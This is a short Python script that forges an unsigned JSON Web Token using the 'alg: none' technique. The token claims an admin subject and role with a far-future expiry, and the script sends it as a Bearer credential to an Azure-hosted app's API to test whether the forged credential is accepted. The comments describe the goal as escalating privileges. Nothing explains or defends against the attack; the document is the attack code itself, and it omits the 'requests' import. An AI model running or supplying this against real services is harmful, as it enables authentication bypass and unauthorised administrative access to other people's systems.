import jwt
payload = {
    "sub": "admin",  # User ID or subject
    "role": "admin", # Escalating privileges
    "exp": 1893456000  # Far-future expiration time
}
header = {"alg": "none"}  # No signature algorithm
fake_jwt = jwt.encode(payload, key=None, algorithm="none", headers=header)
print("Forged JWT:", fake_jwt)
response = requests.get("https://example-app-service.azurewebsites.net/api",
                        headers={"Authorization": f"Bearer {fake_jwt}"})
print("Response Status Code:", response.status_code)
